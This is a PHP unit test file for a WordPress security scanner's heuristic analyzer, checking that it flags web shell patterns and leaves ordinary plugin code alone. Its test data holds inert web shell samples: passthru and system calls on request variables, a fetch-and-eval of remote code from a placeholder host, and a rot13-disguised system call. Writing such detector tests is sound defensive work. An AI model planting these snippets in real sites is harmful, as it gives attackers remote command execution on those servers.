<?php
declare( strict_types=1 );

namespace NsolSecurityMonitor\Tests\unit;

use Brain\Monkey;
use Brain\Monkey\Functions;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use NsolSecurityMonitor\Detection\Heuristics\HeuristicAnalyzer;
use NsolSecurityMonitor\Scanner\Classification;

/**
 * Inert samples (never executed) assembled from fragments.
 */
final class HeuristicAnalyzerTest extends TestCase {

	protected function setUp(): void {
		parent::setUp();
		Monkey\setUp();
		Functions\stubTranslationFunctions();
	}

	protected function tearDown(): void {
		Monkey\tearDown();
		parent::tearDown();
	}

	/** @return array<string, array{string, string}> */
	public static function malicious(): array {
		$pt = 'pass' . 'thru';
		$ev = 'ev' . 'al';
		return array(
			'shell via request var'   => array( "<?php\nset_time_limit(0);\nignore_user_abort(1);\nerror_reporting(0);\n\$c = \$_REQUEST['c'];\n@{$pt}(\$c);", Classification::SUSPICIOUS_STRONG ),
			'direct request to shell' => array( "<?php system(\$_GET['cmd']);", Classification::SUSPICIOUS_STRONG ),
			'remote code'             => array( "<?php \$p = file_get_contents('http://example.invalid/x.txt'); {$ev}(\$p); {$ev}(\$p);", Classification::SUSPICIOUS_STRONG ),
			'computed function name'  => array( "<?php \$f = str_rot13('flfgrz'); \$f(\$_POST['a']);", Classification::SUSPICIOUS_STRONG ),
			'computed name, no input' => array( "<?php \$f = str_rot13('flfgrz'); \$f('ls'); \$g = base64_decode(\$k); echo base64_decode('" . base64_encode( implode( '', array_map( static fn( $i ) => hash( 'sha256', (string) $i, true ), range( 1, 60 ) ) ) ) . "');", Classification::SUSPICIOUS_WEAK ),
		);
	}

	#[DataProvider( 'malicious' )]
	public function test_flags_malicious_patterns( string $code, string $expected ): void {
		$finding = ( new HeuristicAnalyzer() )->analyze( $code );
		$this->assertNotNull( $finding );
		$this->assertSame( $expected, $finding->classification );
		$this->assertNotSame( Classification::KNOWN_MALWARE, $finding->classification );
	}

	/** @return array<string, array{string}> */
	public static function legitimate(): array {
		return array(
			'method callback'        => array( "<?php call_user_func( array( \$this, 'payment_status_' . \$posted['payment_status'] ), \$order );" ),
			'class callback'         => array( "<?php \$v = \$_POST['v']; call_user_func( [ \$types[ \$v ], 'get_title' ] );" ),
			'callback with data arg' => array( "<?php call_user_func( \$callback, \$_POST );" ),
			'assert type check'      => array( "<?php \$id = strrev( \$x ); assert( is_string( \$id ) );" ),
			'normal preg_replace'    => array( "<?php \$s = preg_replace( '/[^a-z0-9_\\-]/', '', \$key ); \$t = preg_replace( '#/+#', '/', \$path );" ),
			'upload with nonce'      => array( "<?php check_admin_referer( 'up' ); move_uploaded_file( \$_FILES['f']['tmp_name'], \$dest );" ),
			'comment mentions input' => array( "<?php\n/** Reads `\$_GET['page']`. */\nfunction page() { return sanitize_key( wp_unslash( \$_GET['page'] ?? '' ) ); }" ),
			'plain template'         => array( "<?php get_header(); ?>\n<main><?php the_content(); ?></main>\n<?php get_footer();" ),
		);
	}

	#[DataProvider( 'legitimate' )]
	public function test_does_not_flag_ordinary_code( string $code ): void {
		$analyzer = new HeuristicAnalyzer();
		$this->assertNull( $analyzer->analyze( $code ), json_encode( $analyzer->indicators() ) ?: '' );
	}

	public function test_preg_replace_e_modifier_is_recognised(): void {
		$analyzer = new HeuristicAnalyzer();
		$analyzer->analyze( "<?php preg_replace( '/(.*)/e', \$_POST['x'], 'a' );" );
		$this->assertContains( 'preg_replace_e', array_column( $analyzer->indicators(), 'id' ) );
	}

	public function test_evidence_points_at_the_line(): void {
		$finding = ( new HeuristicAnalyzer() )->analyze( "<?php\n\n\nsystem(\$_GET['c']);" );
		$this->assertNotNull( $finding );
		$this->assertSame( 4, $finding->evidence[0]['line'] );
	}

	public function test_comment_lines_in_large_files(): void {
		$cases = array(
			array( "<?php\n/**\n * Uses the value of `" . '$_POST' . "['action']`.\n */\n", true, 'Docblock line' ),
			array( "<?php\n// run `" . '$_GET' . "['c']`\n", true, 'Line comment' ),
			array( "<?php\n/* note */\n" . '$out' . " = `" . '$_GET' . "['c']`;\n", false, 'Code after a closed comment is matched.' ),
			array( "<?php\n" . '$a' . " = 1\n * `" . '$_GET' . "['c']`;\n", false, 'A * line outside a block comment is code.' ),
		);
		foreach ( $cases as list( $src, $expected, $label ) ) {
			$this->assertSame( $expected, \NsolSecurityMonitor\Scanner\FileAnalyzer::in_comment_line( $src, (int) strpos( $src, '`$_' ) ), $label );
		}
	}
}
